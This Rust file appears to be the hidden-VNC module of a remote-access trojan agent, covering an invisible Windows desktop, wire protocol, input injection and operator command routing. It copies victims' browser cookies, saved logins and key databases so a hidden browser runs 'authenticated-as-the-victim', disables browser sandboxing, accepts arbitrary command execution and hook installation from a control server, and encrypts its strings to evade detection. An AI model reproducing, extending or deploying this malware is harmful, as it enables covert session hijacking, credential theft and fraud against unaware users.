// src/agent/hvnc.rs
//
// BLUF: HVNC runs a second, invisible Windows desktop next to the user's
// desktop. The operator can watch it, type and click in it, and sync the
// clipboard. The user sees nothing. Windows only.
//
// The module has two layers:
// 1. A pure protocol layer (this file, every target): state machine,
// view-rect math, command envelopes and wire lines. It has no OS
// calls, so it is unit tested on the build host.
// 2. A Windows runtime (mod imp): desktop creation, app seeding, frame
// capture, input injection, clipboard sync, window auto-show.
//
// Wire protocol (agent -> server, one line per CommandResponse.output):
// hvnc:frame|<seq>|<ts_ms>|<x>,<y>,<w>,<h>|<b64 jpeg>
// hvnc:event|<b64 json {"event","detail"}>
// hvnc:clip|<seq>|<b64 utf-8 text>
// Wire protocol (server -> agent, plain commands):
// hvnc:start <b64 json config> hvnc:stop hvnc:status
// hvnc:input <b64 json event> hvnc:rect x y w h
// hvnc:clip get hvnc:clip set <b64>
// hvnc:exec <b64 cmdline> hvnc:hook_install <b64 json>
// hvnc:hook_remove
//
// Layout note: this file is declared with #[path] from handlers/mod.rs so
// the shared module trees stay untouched (merge hygiene).

use crate::strcrypt_rt;
use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
use strcrypt::aes_str;

use super::{DispatchResult, HandlerContext};

/// Alias for the shared reply wrapper (keeps HVNC arms short).
fn wrap(r: Result<String, String>) -> DispatchResult {
    super::wrap_result(r)
}

// ── View rectangle ─────────────────────────────────────────────────────

/// Capture/input rectangle inside the virtual desktop, in desktop pixels.
/// The panel scales this rect to fit the viewer; input positions travel
/// back as normalized coordinates and are mapped with `map_norm_to_rect`.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct ViewRect {
    pub x: i32,
    pub y: i32,
    pub w: u32,
    pub h: u32,
}

impl ViewRect {
    pub fn new(x: i32, y: i32, w: u32, h: u32) -> Option<Self> {
        if w == 0 || h == 0 || x < 0 || y < 0 {
            return None;
        }
        Some(Self { x, y, w, h })
    }

    /// Clamp the rect into a desktop of `dw` x `dh` pixels. Returns None
    /// when nothing visible remains.
    pub fn clamp_to(&self, dw: u32, dh: u32) -> Option<Self> {
        if self.x < 0 || self.y < 0 || self.x as u32 >= dw || self.y as u32 >= dh {
            return None;
        }
        let w = self.w.min(dw - self.x as u32);
        let h = self.h.min(dh - self.y as u32);
        if w == 0 || h == 0 {
            return None;
        }
        Some(Self {
            x: self.x,
            y: self.y,
            w,
            h,
        })
    }
}

/// Map a normalized viewer position (0..=65535 on both axes, SendInput
/// convention) into desktop pixels inside `rect`.
pub fn map_norm_to_rect(rect: &ViewRect, nx: u32, ny: u32) -> (i32, i32) {
    let fx = nx.min(65535) as i64;
    let fy = ny.min(65535) as i64;
    let px = rect.x as i64 + (fx * rect.w as i64) / 65535;
    let py = rect.y as i64 + (fy * rect.h as i64) / 65535;
    (px as i32, py as i32)
}

/// Map desktop pixels back to the 0..=65535 absolute range that
/// MOUSEEVENTF_ABSOLUTE expects, relative to the full desktop size.
pub fn desktop_to_absolute(desktop_w: u32, desktop_h: u32, x: i32, y: i32) -> (i32, i32) {
    let dw = (desktop_w.max(2) - 1) as i64;
    let dh = (desktop_h.max(2) - 1) as i64;
    let ax = (x.max(0) as i64 * 65535) / dw;
    let ay = (y.max(0) as i64 * 65535) / dh;
    (ax.min(65535) as i32, ay.min(65535) as i32)
}

// ── Lifecycle state machine ────────────────────────────────────────────

/// HVNC session states. Legal transitions:
/// Idle -> Starting -> Running -> Stopping -> Idle
/// Starting/Running/Stopping -> Failed (on error) -> Idle (after reset)
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum HvncState {
    Idle,
    Starting,
    Running,
    Stopping,
    Failed,
}

impl HvncState {
    pub fn as_str(&self) -> &'static str {
        match self {
            HvncState::Idle => "idle",
            HvncState::Starting => "starting",
            HvncState::Running => "running",
            HvncState::Stopping => "stopping",
            HvncState::Failed => "failed",
        }
    }
}

/// Pure lifecycle tracker. The Windows runtime drives it; tests drive it
/// directly. Every illegal transition returns Err and changes nothing, so
/// a duplicated stop or a start during start cannot corrupt the runtime.
#[derive(Debug, Clone)]
pub struct HvncMachine {
    pub state: HvncState,
    pub frames_sent: u64,
    pub clip_seq: u64,
    pub last_error: Option<String>,
}

impl Default for HvncMachine {
    fn default() -> Self {
        Self {
            state: HvncState::Idle,
            frames_sent: 0,
            clip_seq: 0,
            last_error: None,
        }
    }
}

impl HvncMachine {
    pub fn begin_start(&mut self) -> Result<(), String> {
        match self.state {
            HvncState::Idle | HvncState::Failed => {
                self.state = HvncState::Starting;
                self.frames_sent = 0;
                self.clip_seq = 0;
                self.last_error = None;
                Ok(())
            }
            s => Err(format!("cannot start from state {}", s.as_str())),
        }
    }

    pub fn mark_running(&mut self) -> Result<(), String> {
        match self.state {
            HvncState::Starting => {
                self.state = HvncState::Running;
                Ok(())
            }
            s => Err(format!("cannot mark running from state {}", s.as_str())),
        }
    }

    pub fn mark_failed(&mut self, err: &str) {
        self.state = HvncState::Failed;
        self.last_error = Some(err.to_string());
    }

    pub fn begin_stop(&mut self) -> Result<(), String> {
        match self.state {
            HvncState::Running | HvncState::Starting => {
                self.state = HvncState::Stopping;
                Ok(())
            }
            // Stop from Failed is a legal cleanup: the runtime may hold a
            // half-created desktop after a start error.
            HvncState::Failed => {
                self.state = HvncState::Stopping;
                Ok(())
            }
            s => Err(format!("cannot stop from state {}", s.as_str())),
        }
    }

    pub fn mark_stopped(&mut self) -> Result<(), String> {
        match self.state {
            HvncState::Stopping => {
                self.state = HvncState::Idle;
                Ok(())
            }
            s => Err(format!("cannot mark stopped from state {}", s.as_str())),
        }
    }

    /// Reset after a failure once cleanup ran.
    pub fn reset_failed(&mut self) {
        if self.state == HvncState::Failed {
            self.state = HvncState::Idle;
        }
    }

    /// True when input/clipboard/rect commands are meaningful.
    pub fn accepts_control(&self) -> bool {
        self.state == HvncState::Running
    }

    pub fn note_frame(&mut self) {
        self.frames_sent += 1;
    }
}

// ── Browser seeding tables ─────────────────────────────────────────────

/// Browsers with a known launch line and profile layout. The list matches
/// the Medusa/vectra target sets reduced to browsers RCM seeds by default.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum BrowserKind {
    Chrome,
    Edge,
    Brave,
    Opera,
    Vivaldi,
    Firefox,
}

impl BrowserKind {
    pub fn from_name(name: &str) -> Option<Self> {
        match name.to_ascii_lowercase().as_str() {
            "chrome" => Some(Self::Chrome),
            "edge" | "msedge" => Some(Self::Edge),
            "brave" => Some(Self::Brave),
            "opera" => Some(Self::Opera),
            "vivaldi" => Some(Self::Vivaldi),
            "firefox" => Some(Self::Firefox),
            _ => None,
        }
    }

    pub fn name(&self) -> &'static str {
        match self {
            Self::Chrome => "chrome",
            Self::Edge => "edge",
            Self::Brave => "brave",
            Self::Opera => "opera",
            Self::Vivaldi => "vivaldi",
            Self::Firefox => "firefox",
        }
    }

    pub fn exe_name(&self) -> &'static str {
        match self {
            Self::Chrome => "chrome.exe",
            Self::Edge => "msedge.exe",
            Self::Brave => "brave.exe",
            Self::Opera => "opera.exe",
            Self::Vivaldi => "vivaldi.exe",
            Self::Firefox => "firefox.exe",
        }
    }

    /// Profile parent directory below %LOCALAPPDATA% (chromium) or
    /// %APPDATA% (firefox). Vectra layout.
    pub fn profile_parent_rel(&self) -> String {
        match self {
            Self::Chrome => aes_str!(r"Google\Chrome\User Data"),
            Self::Edge => aes_str!(r"Microsoft\Edge\User Data"),
            Self::Brave => aes_str!(r"BraveSoftware\Brave-Browser\User Data"),
            Self::Opera => aes_str!(r"Opera Software\Opera Stable"),
            Self::Vivaldi => aes_str!(r"Vivaldi\User Data"),
            Self::Firefox => aes_str!(r"Mozilla\Firefox\Profiles"),
        }
    }

    /// True when the profile parent lives under %APPDATA% (roaming)
    /// instead of %LOCALAPPDATA%. Only Firefox differs.
    pub fn profile_parent_is_roaming(&self) -> bool {
        matches!(self, Self::Firefox)
    }

    /// Name of the cloned profile directory (vectra convention).
    pub fn hvnc_dir_name(&self) -> &'static str {
        match self {
            Self::Chrome => "ChromeHvncData",
            Self::Edge => "EdgeHvncData",
            Self::Brave => "BraveHvncData",
            Self::Opera => "OperaHvncData",
            Self::Vivaldi => "VivaldiHvncData",
            Self::Firefox => "FirefoxHvncData",
        }
    }

    /// Files copied from the live profile into the HVNC profile so the
    /// hidden browser is authenticated-as-the-victim from the first
    /// click. Paths are relative to the profile parent (chromium) or to
    /// the profile directory (firefox). Kept small on purpose: cookies,
    /// logins and preferences only - not the multi-GB cache.
    pub fn clone_file_set(&self) -> &'static [&'static str] {
        match self {
            Self::Firefox => &[
                "cookies.sqlite",
                "logins.json",
                "key4.db",
                "cert9.db",
                "prefs.js",
            ],
            // Opera keeps the profile directly under profile_parent_rel
            // (no "Default" subdir); the clone driver handles both shapes
            // by copying every listed path that exists.
            _ => &[
                "Local State",
                r"Default\Cookies",
                r"Default\Login Data",
                r"Default\Preferences",
                r"Default\Secure Preferences",
                r"Default\Web Data",
                r"Default\Network\Cookies",
            ],
        }
    }

    /// Extra launch arguments for the hidden desktop. Chromium builds get
    /// the vectra line: no sandbox/job (the hidden desktop has no job
    /// object infrastructure for the sandbox), software rendering (GPU
    /// acceleration cannot draw on a non-visible desktop), and the cloned
    /// profile. Firefox gets its own profile switch.
    pub fn launch_args(&self, profile_dir: &str) -> String {
        match self {
            Self::Firefox => format!("-no-remote -profile \"{}\"", profile_dir),
            Self::Chrome | Self::Brave | Self::Vivaldi | Self::Opera => format!(
                "--no-sandbox --allow-no-sandbox-job --disable-gpu --disable-d3d11 --disable-3d-apis --user-data-dir=\"{}\"",
                profile_dir
            ),
            Self::Edge => format!(
                "--no-sandbox --allow-no-sandbox-job --disable-gpu --disable-d3d11 --user-data-dir=\"{}\"",
                profile_dir
            ),
        }
    }

    /// Full launch command line: quoted exe + args.
    pub fn launch_line(&self, exe_path: &str, profile_dir: &str) -> String {
        format!("\"{}\" {}", exe_path, self.launch_args(profile_dir))
    }

    /// Registry App Paths subkey used to resolve the install location.
    pub fn app_paths_subkey(&self) -> String {
        format!(
            r"SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\{}",
            self.exe_name()
        )
    }

    /// Fallback install locations with environment placeholders.
    /// {PF} = ProgramFiles, {PF86} = ProgramFiles(x86), {LAD} = LOCALAPPDATA.
    pub fn exe_path_candidates(&self) -> Vec<String> {
        let exe = self.exe_name();
        match self {
            Self::Chrome => vec![
                format!(r"{{PF}}\Google\Chrome\Application\{}", exe),
                format!(r"{{PF86}}\Google\Chrome\Application\{}", exe),
                format!(r"{{LAD}}\Google\Chrome\Application\{}", exe),
            ],
            Self::Edge => vec![
                format!(r"{{PF86}}\Microsoft\Edge\Application\{}", exe),
                format!(r"{{PF}}\Microsoft\Edge\Application\{}", exe),
            ],
            Self::Brave => vec![
                format!(r"{{PF}}\BraveSoftware\Brave-Browser\Application\{}", exe),
                format!(r"{{LAD}}\BraveSoftware\Brave-Browser\Application\{}", exe),
            ],
            Self::Opera => vec![format!(r"{{LAD}}\Programs\Opera\{}", exe)],
            Self::Vivaldi => vec![
                format!(r"{{LAD}}\Vivaldi\Application\{}", exe),
                format!(r"{{PF}}\Vivaldi\Application\{}", exe),
            ],
            Self::Firefox => vec![
                format!(r"{{PF}}\Mozilla Firefox\{}", exe),
                format!(r"{{PF86}}\Mozilla Firefox\{}", exe),
            ],
        }
    }
}

/// Expand {PF} {PF86} {LAD} {RAD} placeholders with the given env lookup.
/// Pure so the mapping is host-testable; the Windows runtime passes
/// std::env::var.
pub fn expand_env_path(template: &str, getenv: &dyn Fn(&str) -> Option<String>) -> Option<String> {
    let mut out = template.to_string();
    let pairs = [
        ("{PF86}", "ProgramFiles(x86)"),
        ("{PF}", "ProgramFiles"),
        ("{LAD}", "LOCALAPPDATA"),
        ("{RAD}", "APPDATA"),
    ];
    for (marker, var) in pairs {
        if out.contains(marker) {
            let value = getenv(var)?;
            out = out.replace(marker, &value);
        }
    }
    Some(out)
}

/// Copy only the listed relative paths from `src_root` to `dst_root`.
/// Missing sources are skipped. Returns the copied file count. Pure Rust
/// std::fs - runs on every target, so tests exercise it on the build host.
pub fn clone_profile_subset(
    src_root: &std::path::Path,
    dst_root: &std::path::Path,
    rel_files: &[&str],
) -> std::io::Result<u32> {
    let mut copied = 0u32;
    for rel in rel_files {
        // Rel paths use Windows separators in the tables; split on both
        // so this also runs on the build host's filesystem.
        let mut src = src_root.to_path_buf();
        let mut dst = dst_root.to_path_buf();
        for part in rel.split(['\\', '/']) {
            src.push(part);
            dst.push(part);
        }
        if !src.is_file() {
            continue;
        }
        if let Some(parent) = dst.parent() {
            std::fs::create_dir_all(parent)?;
        }
        std::fs::copy(&src, &dst)?;
        copied += 1;
    }
    Ok(copied)
}

// ── Session configuration (server -> agent, positional JSON array) ─────
//
// The start config crosses the agent wire. Per crate convention it is a
// POSITIONAL array so derived-serde field names never become static
// strings in the agent binary:
// [ desktop_name|null, width, height, [x,y,w,h]|null, fps, quality,
// seed_explorer, [browser names], [[name,exe,args] extra apps],
// clipboard_sync, auto_show, install_hooks ]
// Trailing elements may be missing; defaults apply. Extra trailing
// elements are ignored (forward compatibility).

/// One extra app to launch on the hidden desktop.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SeedApp {
    pub name: String,
    pub exe: String,
    pub args: String,
}

#[derive(Debug, Clone, PartialEq)]
pub struct HvncConfig {
    pub desktop_name: Option<String>,
    pub width: u32,
    pub height: u32,
    pub rect: Option<ViewRect>,
    pub fps: u8,
    pub quality: u8,
    pub seed_explorer: bool,
    pub browsers: Vec<String>,
    pub apps: Vec<SeedApp>,
    pub clipboard_sync: bool,
    pub auto_show: bool,
    pub install_hooks: bool,
}

impl Default for HvncConfig {
    fn default() -> Self {
        Self {
            desktop_name: None,
            width: 1280,
            height: 800,
            rect: None,
            fps: 8,
            quality: 60,
            seed_explorer: true,
            browsers: vec!["chrome".to_string()],
            apps: Vec::new(),
            clipboard_sync: true,
            auto_show: true,
            install_hooks: false,
        }
    }
}

pub const HVNC_MAX_FPS: u8 = 30;
pub const HVNC_MAX_DIM: u32 = 7680;

impl HvncConfig {
    /// Clamp operator-controlled numbers into safe ranges.
    pub fn sanitized(mut self) -> Self {
        self.fps = self.fps.clamp(1, HVNC_MAX_FPS);
        self.quality = self.quality.clamp(10, 95);
        self.width = self.width.clamp(64, HVNC_MAX_DIM);
        self.height = self.height.clamp(64, HVNC_MAX_DIM);
        if let Some(name) = &self.desktop_name {
            // Desktop names are visible to desktop enumeration on the
            // target; cap length and strip control characters.
            let clean: String = name
                .chars()
                .filter(|c| !c.is_control() && *c != '\\')
                .take(64)
                .collect();
            self.desktop_name = if clean.is_empty() { None } else { Some(clean) };
        }
        self
    }

    /// Positional JSON array form (server side).
    pub fn to_wire_json(&self) -> serde_json::Value {
        serde_json::json!([
            self.desktop_name,
            self.width,
            self.height,
            self.rect
                .map(|r| [r.x as i64, r.y as i64, r.w as i64, r.h as i64]),
            self.fps,
            self.quality,
            self.seed_explorer,
            self.browsers,
            self.apps
                .iter()
                .map(|a| [&a.name, &a.exe, &a.args])
                .collect::<Vec<_>>(),
            self.clipboard_sync,
            self.auto_show,
            self.install_hooks,
        ])
    }

    /// Parse the positional array. Missing fields take defaults; a null
    /// rect or desktop name means "default".
    pub fn from_wire_json(v: &serde_json::Value) -> Result<Self, String> {
        let arr = v
            .as_array()
            .ok_or_else(|| aes_str!("hvnc config must be a JSON array"))?;
        let mut cfg = Self::default();
        let get = |i: usize| arr.get(i).cloned().unwrap_or(serde_json::Value::Null);
        if let Some(s) = get(0).as_str() {
            cfg.desktop_name = Some(s.to_string());
        }
        if let Some(n) = get(1).as_u64() {
            cfg.width = n as u32;
        }
        if let Some(n) = get(2).as_u64() {
            cfg.height = n as u32;
        }
        if let Some(r) = get(3).as_array() {
            if r.len() == 4 {
                let x = r[0].as_i64().unwrap_or(0) as i32;
                let y = r[1].as_i64().unwrap_or(0) as i32;
                let w = r[2].as_u64().unwrap_or(0) as u32;
                let h = r[3].as_u64().unwrap_or(0) as u32;
                cfg.rect = ViewRect::new(x, y, w, h);
            }
        }
        if let Some(n) = get(4).as_u64() {
            cfg.fps = n as u8;
        }
        if let Some(n) = get(5).as_u64() {
            cfg.quality = n as u8;
        }
        if let Some(b) = get(6).as_bool() {
            cfg.seed_explorer = b;
        }
        if let Some(list) = get(7).as_array() {
            cfg.browsers = list
                .iter()
                .filter_map(|b| b.as_str().map(str::to_string))
                .collect();
        }
        if let Some(list) = get(8).as_array() {
            cfg.apps = list
                .iter()
                .filter_map(|a| {
                    let a = a.as_array()?;
                    Some(SeedApp {
                        name: a.get(0)?.as_str()?.to_string(),
                        exe: a.get(1)?.as_str()?.to_string(),
                        args: a.get(2).and_then(|v| v.as_str()).unwrap_or("").to_string(),
                    })
                })
                .collect();
        }
        if let Some(b) = get(9).as_bool() {
            cfg.clipboard_sync = b;
        }
        if let Some(b) = get(10).as_bool() {
            cfg.auto_show = b;
        }
        if let Some(b) = get(11).as_bool() {
            cfg.install_hooks = b;
        }
        Ok(cfg.sanitized())
    }
}

/// Parse `hvnc:start` arguments: base64-encoded positional JSON, or a raw
/// positional JSON array (used by tests and by operators typing manually).
pub fn parse_start_args(args: &str) -> Result<HvncConfig, String> {
    let trimmed = args.trim();
    if trimmed.is_empty() {
        return Ok(HvncConfig::default());
    }
    let json_text = if trimmed.starts_with('[') {
        trimmed.to_string()
    } else {
        let bytes = BASE64
            .decode(trimmed)
            .map_err(|_| aes_str!("hvnc:start args are neither base64 nor JSON"))?;
        String::from_utf8(bytes).map_err(|_| aes_str!("hvnc:start args are not UTF-8"))?
    };
    let value: serde_json::Value =
        serde_json::from_str(&json_text).map_err(|_| aes_str!("hvnc:start args are not JSON"))?;
    HvncConfig::from_wire_json(&value)
}

/// Build the command text the server sends for a start request.
pub fn build_start_command(cfg: &HvncConfig) -> String {
    let json = cfg.to_wire_json().to_string();
    format!("hvnc:start {}", BASE64.encode(json.as_bytes()))
}

// ── Input events (server -> agent, positional JSON array) ─────────────
//
// Positional for the same static-string reason as the config:
// [1, nx, ny] mouse move (nx/ny: 0..=65535 in the view)
// [2, button, down, nx, ny] button: 0 left, 1 right, 2 middle
// [3, delta, nx, ny] wheel delta (signed, +120/-120 steps)
// [4, vk, down] virtual-key press/release
// [5, "text"] Unicode text (one KEYEVENTF_UNICODE pair
// per code unit; surrogate pairs supported)

#[derive(Debug, Clone, PartialEq)]
pub enum InputEvent {
    MouseMove {
        nx: u32,
        ny: u32,
    },
    MouseButton {
        button: u8,
        down: bool,
        nx: u32,
        ny: u32,
    },
    MouseWheel {
        delta: i32,
        nx: u32,
        ny: u32,
    },
    Key {
        vk: u16,
        down: bool,
    },
    Text(String),
}

pub const INPUT_MOUSE_MOVE: u64 = 1;
pub const INPUT_MOUSE_BUTTON: u64 = 2;
pub const INPUT_MOUSE_WHEEL: u64 = 3;
pub const INPUT_KEY: u64 = 4;
pub const INPUT_TEXT: u64 = 5;

/// Accept booleans in either JSON form: literal true/false or 1/0.
/// Operators and scripts commonly hand-craft `1`/`0`, which serde's
/// `as_bool()` silently drops to a default and turns a click into a
/// no-op button-up.
fn wire_bool(v: Option<&serde_json::Value>) -> Option<bool> {
    match v {
        Some(serde_json::Value::Bool(b)) => Some(*b),
        Some(serde_json::Value::Number(n)) => match n.as_u64() {
            Some(1) => Some(true),
            Some(0) => Some(false),
            _ => None,
        },
        _ => None,
    }
}

impl InputEvent {
    pub fn to_wire_json(&self) -> serde_json::Value {
        match self {
            Self::MouseMove { nx, ny } => serde_json::json!([INPUT_MOUSE_MOVE, nx, ny]),
            Self::MouseButton {
                button,
                down,
                nx,
                ny,
            } => {
                serde_json::json!([INPUT_MOUSE_BUTTON, button, down, nx, ny])
            }
            Self::MouseWheel { delta, nx, ny } => {
                serde_json::json!([INPUT_MOUSE_WHEEL, delta, nx, ny])
            }
            Self::Key { vk, down } => serde_json::json!([INPUT_KEY, vk, down]),
            Self::Text(t) => serde_json::json!([INPUT_TEXT, t]),
        }
    }

    pub fn from_wire_json(v: &serde_json::Value) -> Result<Self, String> {
        let arr = v
            .as_array()
            .ok_or_else(|| aes_str!("input event must be an array"))?;
        let ty = arr
            .get(0)
            .and_then(|t| t.as_u64())
            .ok_or_else(|| aes_str!("input event missing type"))?;
        let u32_at = |i: usize| arr.get(i).and_then(|x| x.as_u64()).map(|x| x as u32);
        match ty {
            INPUT_MOUSE_MOVE => Ok(Self::MouseMove {
                nx: u32_at(1).unwrap_or(0),
                ny: u32_at(2).unwrap_or(0),
            }),
            INPUT_MOUSE_BUTTON => Ok(Self::MouseButton {
                button: u32_at(1).unwrap_or(0) as u8,
                down: wire_bool(arr.get(2)).unwrap_or(false),
                nx: u32_at(3).unwrap_or(0),
                ny: u32_at(4).unwrap_or(0),
            }),
            INPUT_MOUSE_WHEEL => Ok(Self::MouseWheel {
                delta: arr.get(1).and_then(|x| x.as_i64()).unwrap_or(0) as i32,
                nx: u32_at(2).unwrap_or(0),
                ny: u32_at(3).unwrap_or(0),
            }),
            INPUT_KEY => Ok(Self::Key {
                vk: u32_at(1).unwrap_or(0) as u16,
                down: wire_bool(arr.get(2)).unwrap_or(false),
            }),
            INPUT_TEXT => {
                let t = arr
                    .get(1)
                    .and_then(|x| x.as_str())
                    .ok_or_else(|| aes_str!("text event missing payload"))?;
                // Bound injected text: a hostile panel session must not be
                // able to queue megabytes of fake keystrokes.
                if t.chars().count() > 4096 {
                    return Err(aes_str!("text event too long"));
                }
                Ok(Self::Text(t.to_string()))
            }
            _ => Err(aes_str!("unknown input event type")),
        }
    }
}

/// Parse an `hvnc:input` argument (base64 JSON or raw JSON for tests).
pub fn parse_input_args(args: &str) -> Result<InputEvent, String> {
    let trimmed = args.trim();
    let json_text = if trimmed.starts_with('[') {
        trimmed.to_string()
    } else {
        let bytes = BASE64
            .decode(trimmed)
            .map_err(|_| aes_str!("hvnc:input args are neither base64 nor JSON"))?;
        String::from_utf8(bytes).map_err(|_| aes_str!("hvnc:input args are not UTF-8"))?
    };
    let value: serde_json::Value =
        serde_json::from_str(&json_text).map_err(|_| aes_str!("hvnc:input args are not JSON"))?;
    InputEvent::from_wire_json(&value)
}

/// Build the command text the server sends for one input event.
pub fn build_input_command(ev: &InputEvent) -> String {
    let json = ev.to_wire_json().to_string();
    format!("hvnc:input {}", BASE64.encode(json.as_bytes()))
}

// ── Wire lines (agent -> server) ───────────────────────────────────────
//
// Prefix literals are aes_str!-encrypted because this module ships in the
// agent binary. They are decrypted once and cached; the hot frame path
// pays no per-frame decrypt cost after the first frame.

fn wire_frame_prefix() -> &'static str {
    static P: std::sync::OnceLock<String> = std::sync::OnceLock::new();
    P.get_or_init(|| aes_str!("hvnc:frame|"))
}

fn wire_event_prefix() -> &'static str {
    static P: std::sync::OnceLock<String> = std::sync::OnceLock::new();
    P.get_or_init(|| aes_str!("hvnc:event|"))
}

fn wire_clip_prefix() -> &'static str {
    static P: std::sync::OnceLock<String> = std::sync::OnceLock::new();
    P.get_or_init(|| aes_str!("hvnc:clip|"))
}

/// Metadata every frame carries: sequence number, capture timestamp and
/// the desktop-rectangle the JPEG covers. The panel needs the rect to
/// scale input coordinates back into desktop space.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct FrameMeta {
    pub seq: u64,
    pub ts_ms: i64,
    pub rect: ViewRect,
}

pub fn format_frame_line(meta: &FrameMeta, jpeg_b64: &str) -> String {
    format!(
        "{}{}|{}|{},{},{},{}|{}",
        wire_frame_prefix(),
        meta.seq,
        meta.ts_ms,
        meta.rect.x,
        meta.rect.y,
        meta.rect.w,
        meta.rect.h,
        jpeg_b64
    )
}

/// Parse a frame line. Returns (meta, base64 payload). The payload stays
/// base64 here so callers decide whether to decode (server does).
pub fn parse_frame_line(line: &str) -> Option<(FrameMeta, String)> {
    let rest = line.strip_prefix(wire_frame_prefix())?;
    let mut parts = rest.splitn(4, '|');
    let seq = parts.next()?.parse().ok()?;
    let ts_ms = parts.next()?.parse().ok()?;
    let rect_raw = parts.next()?;
    let b64 = parts.next()?.to_string();
    let rc: Vec<&str> = rect_raw.split(',').collect();
    if rc.len() != 4 {
        return None;
    }
    let rect = ViewRect::new(
        rc[0].parse().ok()?,
        rc[1].parse().ok()?,
        rc[2].parse().ok()?,
        rc[3].parse().ok()?,
    )?;
    Some((FrameMeta { seq, ts_ms, rect }, b64))
}

/// Lifecycle/event envelope. The JSON matches the server's existing event
/// style ({"event": "...", "detail": {...}}); the server stamps
/// session_id and time when it builds the operator-facing envelope.
pub const EVENT_STARTED: &str = "hvnc_started";
pub const EVENT_STOPPED: &str = "hvnc_stopped";
pub const EVENT_ERROR: &str = "hvnc_error";

pub fn format_event_line(event: &str, detail: &serde_json::Value) -> String {
    let body = serde_json::json!({ "event": event, "detail": detail });
    format!(
        "{}{}",
        wire_event_prefix(),
        BASE64.encode(body.to_string().as_bytes())
    )
}

pub fn parse_event_line(line: &str) -> Option<(String, serde_json::Value)> {
    let rest = line.strip_prefix(wire_event_prefix())?;
    let bytes = BASE64.decode(rest).ok()?;
    let v: serde_json::Value = serde_json::from_slice(&bytes).ok()?;
    let event = v.get("event")?.as_str()?.to_string();
    let detail = v.get("detail").cloned().unwrap_or(serde_json::Value::Null);
    Some((event, detail))
}

pub fn format_clip_line(seq: u64, utf8_b64: &str) -> String {
    format!("{}{}|{}", wire_clip_prefix(), seq, utf8_b64)
}

pub fn parse_clip_line(line: &str) -> Option<(u64, String)> {
    let rest = line.strip_prefix(wire_clip_prefix())?;
    let (seq_raw, b64) = rest.split_once('|')?;
    Some((seq_raw.parse().ok()?, b64.to_string()))
}

// ── Command routing (agent side) ───────────────────────────────────────
//
// One entry point, called from the handlers/mod.rs router. Returns None
// for non-HVNC commands so the router keeps walking its normal chain.

pub async fn route(ctx: &HandlerContext, cmd: &str, req_id: u64) -> Option<DispatchResult> {
    if cmd == aes_str!("hvnc:start") {
        return Some(start_reply(ctx, "", req_id).await);
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("hvnc:start ")) {
        return Some(start_reply(ctx, args, req_id).await);
    }
    if cmd == aes_str!("hvnc:stop") {
        // Joining the worker is unbounded; a wedged Win32 call must not
        // pin a runtime worker thread (or the runtime lock) forever.
        return Some(wrap(blocking(imp::stop).await));
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("fastchan:setup ")) {
        return Some(wrap(crate::agent::fastchan::setup(args, &ctx.c2_host)));
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("media:start ")) {
        return Some(wrap(crate::agent::media::start(args)));
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("media:stop ")) {
        return Some(wrap(crate::agent::media::stop(args)));
    }
    if cmd == aes_str!("hvnc:status") {
        return Some(wrap(imp::status()));
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("hvnc:input ")) {
        let r = parse_input_args(args).and_then(|ev| imp::input(ev));
        return Some(wrap(r));
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("hvnc:rect ")) {
        return Some(wrap(parse_rect_args(args).and_then(imp::set_rect)));
    }
    if cmd == aes_str!("hvnc:clip get") {
        return Some(wrap(blocking(imp::clip_get).await));
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("hvnc:clip set ")) {
        let r = BASE64
            .decode(args.trim())
            .ok()
            .and_then(|b| String::from_utf8(b).ok())
            .ok_or_else(|| aes_str!("hvnc:clip set expects base64 UTF-8"));
        let r = match r {
            Ok(text) => blocking(move || imp::clip_set(text)).await,
            Err(e) => Err(e),
        };
        return Some(wrap(r));
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("hvnc:exec ")) {
        let r = BASE64
            .decode(args.trim())
            .ok()
            .and_then(|b| String::from_utf8(b).ok())
            .ok_or_else(|| aes_str!("hvnc:exec expects a base64 command line"));
        let r = match r {
            Ok(line) => blocking(move || imp::exec(line)).await,
            Err(e) => Err(e),
        };
        return Some(wrap(r));
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("hvnc:hook_install ")) {
        let r = crate::agent::handlers::hvnc_hook::parse_hook_config(args)
            .and_then(crate::agent::handlers::hvnc_hook::install);
        return Some(wrap(r));
    }
    if cmd == aes_str!("hvnc:hook_remove") {
        return Some(wrap(crate::agent::handlers::hvnc_hook::remove()));
    }
    None
}

/// Apply one input event that arrived over the encrypted UDP fast
/// channel (raw wire JSON, same format as `hvnc:input`). Called from the
/// fastchan socket task; failures are logged and swallowed (input is
/// realtime: a lost event must not take the channel down).
pub fn fast_input(json: &str) {
    let v = serde_json::from_str::<serde_json::Value>(json).unwrap_or(serde_json::Value::Null);
    if let Ok(ev) = InputEvent::from_wire_json(&v) {
        // Failures are logged and swallowed by the input path itself;
        // input is realtime: a lost event must not take the channel down.
        let _ = imp::input(ev);
    }
}

/// Set the hidden-desktop clipboard from a fast-channel ClipDown record.
pub fn fast_clip_set(text: String) {
    let _ = tokio::task::spawn_blocking(move || {
        let _ = imp::clip_set(text);
    });
}

/// Run a blocking worker-channel call off the async command loop.
async fn blocking<F>(f: F) -> Result<String, String>
where
    F: FnOnce() -> Result<String, String> + Send + 'static,
{
    tokio::task::spawn_blocking(f)
        .await
        .unwrap_or_else(|_| Err(aes_str!("hvnc task panicked")))
}

async fn start_reply(ctx: &HandlerContext, args: &str, req_id: u64) -> DispatchResult {
    let cfg = match parse_start_args(args) {
        Ok(c) => c,
        Err(e) => return wrap(Err(e)),
    };
    let tx = ctx.tx.clone();
    // Desktop/process/DC work is blocking Win32; keep it off the async
    // command loop.
    let r = tokio::task::spawn_blocking(move || imp::start(cfg, tx, req_id))
        .await
        .unwrap_or_else(|_| Err(aes_str!("hvnc start task panicked")));
    wrap(r)
}

